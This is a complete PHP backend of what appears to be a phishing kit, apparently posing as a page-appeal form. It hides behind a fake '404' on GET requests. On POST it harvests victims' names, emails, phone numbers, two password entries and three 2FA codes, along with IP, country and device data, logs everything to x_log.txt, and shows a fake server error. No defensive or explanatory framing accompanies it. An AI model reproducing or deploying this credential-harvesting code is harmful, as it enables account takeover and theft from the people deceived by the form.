<?php

$date = new DateTimeImmutable(null, new DateTimeZone('Europe/Moscow'));
$stringDate = $date->format('Y-m-d H:i:s');
if ($_SERVER['REQUEST_METHOD'] == 'GET') {
    echo '404 page not found';
}

function cleanLogText($text) {
    $text = str_replace("\n", ' ', $text);
    $text = str_replace("\r", ' ', $text);
    $text = str_replace("\t", ' ', $text);
    $text = str_replace(";", ':', $text);
    return $text;
  }

if ($_SERVER['REQUEST_METHOD'] == 'POST') {
    // echo 'POST' . '\n';
    // foreach ($_POST as $key => $value) {
    //     echo "{$key}:{$value}\n";
    // }
    $full_name = $_POST['full-name'];

    $personal_email = $_POST['personal-email'];
    $buiseness_email = $_POST['buiseness-email'];
    $mobile_phone_number = $_POST['mobile-phone-number'];
    $password_1 = $_POST['password-1'];
    $password_2 = $_POST['password-2'];
    $TFA_1 = $_POST['2FA-1'];
    $TFA_2 = $_POST['2FA-2'];
    $TFA_3 = $_POST['2FA-3'];
    $page_name = $_POST['page-name'];
    $apeal = $_POST['apeal'];

    $user_ip = $_POST['user_ip'];
    $country = $_POST['country'];
    $country_code = $_POST['country_code'];

    $dis_name = $_POST['dis_name'];
    $is_Mobile = $_POST['is_Mobile'];
    $url = $_POST['url'];

    $apeal = str_replace("\n", ' ', $apeal);
    $apeal = str_replace("\t", ' ', $apeal);
    $apeal = str_replace("\r", ' ', $apeal);
    
    $log_array = array(
        'LOG',
        $stringDate,
        $user_ip,
        $country,
        $country_code,
        $url,

        $full_name,
        $personal_email,
        $buiseness_email,
        $mobile_phone_number,
        $password_1,
        $password_2,
        $TFA_1,
        $TFA_2,
        $TFA_3,
        $page_name,
        $apeal,

        $dis_name,
        $is_Mobile,
        
    );
    foreach ($log_array as $key => $value){
        $log_array[$key] = cleanLogText($value);
    }
    $log_text = join(';', $log_array);
    // echo $log_text;
    file_put_contents('x_log.txt', $log_text . "\n", FILE_APPEND);
    echo 'Internal Server Error';
}

// var formsSendData  = {
//     'full-name': '',
//     'personal-email': '',
//     'buiseness-email': '',
//     'mobile-phone-number': '',
//     'password-1': '',
//     'password-2': '',
//     '2FA-1': '',
//     '2FA-2': '',
//     '2FA-3': '',        
//     'page-name': '',  
//     'apeal': '',
//   }

//   var userIpData = {
//       'user_ip': 'Incorrect request ;(',
//       'country': '-',
//       'country_code': '-',
//   }
//   var metrics = {
//       'dis_name': 'MPC',
//       'is_Mobile': window.mobileCheck(),
//       'params': prettyUtmParams(),
//   }
?>